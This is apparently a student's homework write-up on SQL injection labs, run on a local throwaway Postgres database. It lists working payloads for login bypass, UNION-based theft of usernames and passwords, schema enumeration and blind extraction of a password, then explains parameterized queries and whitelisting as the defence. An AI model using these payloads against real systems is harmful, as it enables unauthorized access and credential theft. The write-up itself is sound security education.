# Week 9 – SQL injection homework

I did all nine exercises, also the challenging ones.

**How I tested:** I did not do the labs on the PortSwigger website, because you need an account to start them. So I don't have the green "solved" banners. I made a **small copy of every lab query** on my own computer, with a throwaway Postgres database and fake users, and ran every payload there. All results and error messages below come from that. On the real labs the products, passwords and some table names are different.

To run it yourself (you need Docker):

```bash
npm install
npm run db     # start the throwaway database
npm run labs   # run all payloads from labs 1-8
npm test       # test vulnerable.ts and secure.ts
docker compose down -v   # remove the database again
```

I only use these payloads on my own database and on labs that are made for it. On a website of somebody else it is illegal without permission.

In all queries below, everything after `--` is a comment. The database ignores it.

---

## Easy

### 1. Retrieve hidden data

**Payload:** `' OR 1=1--`

**Query:**

```sql
SELECT * FROM products WHERE category = '' OR 1=1--' AND released = 1
```

**Why it worked:** `1=1` is true for every row, and `--` removes `AND released = 1`, so I got all 6 products, also the 2 that are not released.

With only `Gifts'--` I got the 3 products in Gifts, also the hidden one. So `'--` is already enough to remove the `released` check. `OR 1=1` adds all the other categories.

My first test was a single `'`. That gave an error about an "unterminated quoted string". An error like that shows that my input is read as SQL.

### 2. Login bypass

**Payload:** username `administrator'--`, password blank

**Query:**

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

**Why it worked:** the `'` closes the username, and the password check is now part of the comment. The database only looks for a user called `administrator`, finds one, and the app thinks that the login is right.

Without the `'--`, the same username with a blank password gave 0 rows.

### 3. UNION: retrieve data from other tables

**Payload:** `' UNION SELECT username, password FROM users--`

**Query:**

```sql
SELECT name, description FROM products WHERE category = ''
UNION SELECT username, password FROM users--'
```

**Why it worked:** `UNION` puts the rows of my query under the rows of the real query, and the page shows everything it gets. Both queries have two text columns, so they fit together.

I got all three users with their passwords. The username was in the place of the product name, and the password in the place of the description. With the password of `administrator` you can log in the normal way.

---

## Medium

### 4. Determine the number of columns

**Payloads and results:**

| Payload | Result |
|---|---|
| `' ORDER BY 3--` | Works |
| `' ORDER BY 4--` | `ORDER BY position 4 is not in select list` |
| `' UNION SELECT NULL--` | `each UNION query must have the same number of columns` |
| `' UNION SELECT NULL, NULL--` | The same error |
| `' UNION SELECT NULL, NULL, NULL--` | Works |

**Query:**

```sql
SELECT id, name, price FROM products WHERE category = '' ORDER BY 4--'
```

**Why it worked:** `ORDER BY 4` means "sort by column number 4". The first number with an error was **4**, so there is no column 4, and the query has **3 columns**.

`UNION SELECT NULL` works the other way around: it gives errors **until** the number is right. I use `NULL` because it fits in every type of column, so I only test the number of columns and not the types.

### 5. Find a column containing text

**Payloads and results:**

| Payload | Result |
|---|---|
| `' UNION SELECT 'a', NULL, NULL--` | `invalid input syntax for type integer: "a"` |
| `' UNION SELECT NULL, 'a', NULL--` | Works, `a` is in the result |
| `' UNION SELECT NULL, NULL, 'a'--` | `invalid input syntax for type numeric: "a"` |

**Query:**

```sql
SELECT id, name, price FROM products WHERE category = ''
UNION SELECT NULL, 'a', NULL--'
```

**Why it worked:** only column 2 is a text column, so only there `'a'` fits.

**Why does a UNION fail if text lands where a number is expected?** The result of a `UNION` is one table, and every column in a table has one type. In column 1 the real query gives numbers. The database tries to make a number from `'a'`, and that is not possible. With a real text column, like `username`, the error says it even more clearly: `UNION types integer and text cannot be matched`.

### 6. Retrieve multiple values in a single column

**Payload:** `' UNION SELECT NULL, username || '~' || password FROM users--`

**Query:**

```sql
SELECT id, name FROM products WHERE category = ''
UNION SELECT NULL, username || '~' || password FROM users--'
```

**Why it worked:** there is only one text column, and `||` glues the two values together into one text. I got rows like `carlos~montoya`.

The `~` shows where the username stops and the password starts. Without it you would see `carlosmontoya`.

---

## Challenging

### 7. Examine the database

I did this in four steps. The query always starts with `SELECT name, description FROM products WHERE category = '`.

| Step | Payload | Result |
|---|---|---|
| Which database? | `' UNION SELECT @@version, NULL--` | Error, so it is not Microsoft or MySQL |
| | `' UNION SELECT version(), NULL--` | `PostgreSQL 17.12 ...` |
| Which tables? | `' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema = 'public'--` | `products`, `tracking`, `users` and `users_qzkfwd` |
| Which columns? | `' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_name = 'users_qzkfwd'--` | `username_hmvxra` and `password_tbnloe` |
| Get the data | `' UNION SELECT username_hmvxra, password_tbnloe FROM users_qzkfwd--` | All usernames and passwords |

**Query (last step):**

```sql
SELECT name, description FROM products WHERE category = ''
UNION SELECT username_hmvxra, password_tbnloe FROM users_qzkfwd--'
```

**Why it worked:** the database keeps a list of its own tables and columns in `information_schema`, and the app is allowed to read it. So a strange table name like `users_qzkfwd` doesn't protect anything.

The syntax is different for every database. The cheat sheet says that Oracle has no `information_schema`: there you use `all_tables`, and every `SELECT` needs a `FROM`, for example `FROM dual`. In MySQL you need a space after `--`. I only tested Postgres.

### 8. Blind SQL injection

Here the input is a tracking cookie, and the page never shows the result. It only says "Welcome back" when the query finds a row.

| Payload in the cookie | Page |
|---|---|
| `xyz' AND 1=1--` | Welcome back |
| `xyz' AND 1=2--` | Nothing |

**Payload for the password:**

```sql
xyz' AND SUBSTRING((SELECT password FROM users WHERE username = 'administrator'), 1, 1) = 'k'--
```

**Query:**

```sql
SELECT tracking_id FROM tracking WHERE tracking_id = 'xyz'
AND SUBSTRING((SELECT password FROM users WHERE username = 'administrator'), 1, 1) = 'k'--'
```

**Why it worked:** I can't see data, but I can ask yes/no questions. "Welcome back" means yes, and nothing means no.

First I asked how long the password is, with `LENGTH(...) > 1`, `> 2` and so on. It is 20 characters. Then I tried every letter and number for every position. A small script in `practice/labs.ts` did that: it found the whole password in 489 questions. By hand that is a lot of work, but for a computer it is nothing. So hiding the result is not a good defense.

### 9. Now defend it

- The broken endpoint: [`src/vulnerable.ts`](src/vulnerable.ts)
- The safe endpoint: [`src/secure.ts`](src/secure.ts)
- The tests: [`tests/injection.test.ts`](tests/injection.test.ts)

**Why does `$1` stop the attack, and concatenation doesn't?**

With concatenation, my input is glued into the SQL text before the database reads it. The database can't see which part the developer wrote and which part came from the visitor. So a `'` can end the string, and the rest becomes SQL.

With `$1`, the SQL text and the value are sent separately. The database first reads the query, with an empty place in it, and then fills in the value. The query can't change anymore. `' OR 1=1--` is then only a strange name for a category.

**Why can't `ORDER BY` and column names be parameterized?**

`$1` can only be a **value**. The database must know which columns it needs when it reads the query, and at that moment the value is not there yet. `ORDER BY $1` with `price` sorts by the word "price", which is the same for every row. I tested it: there is no error, but the products are not sorted by price.

So I use a whitelist. The visitor can choose `name` or `price`, and my code puts its own text in the query. The text of the visitor never goes into the SQL.

**Bonus: the payload from Lab 1**

| | `vulnerable.ts` | `secure.ts` | Only `$1`, without Zod |
|---|---|---|---|
| `Gifts` | 2 products | 2 products | – |
| `' OR 1=1--` | Shows unreleased products | `400` | 0 products |
| `' UNION SELECT username, password FROM users--` | Shows the passwords | `400` | 0 products |

Zod already refuses the payloads, so they never reach the database. That is why I also tested `$1` alone: it stops the attack by itself. I use both. `$1` is the real protection, and Zod gives a clear error when the category doesn't exist.
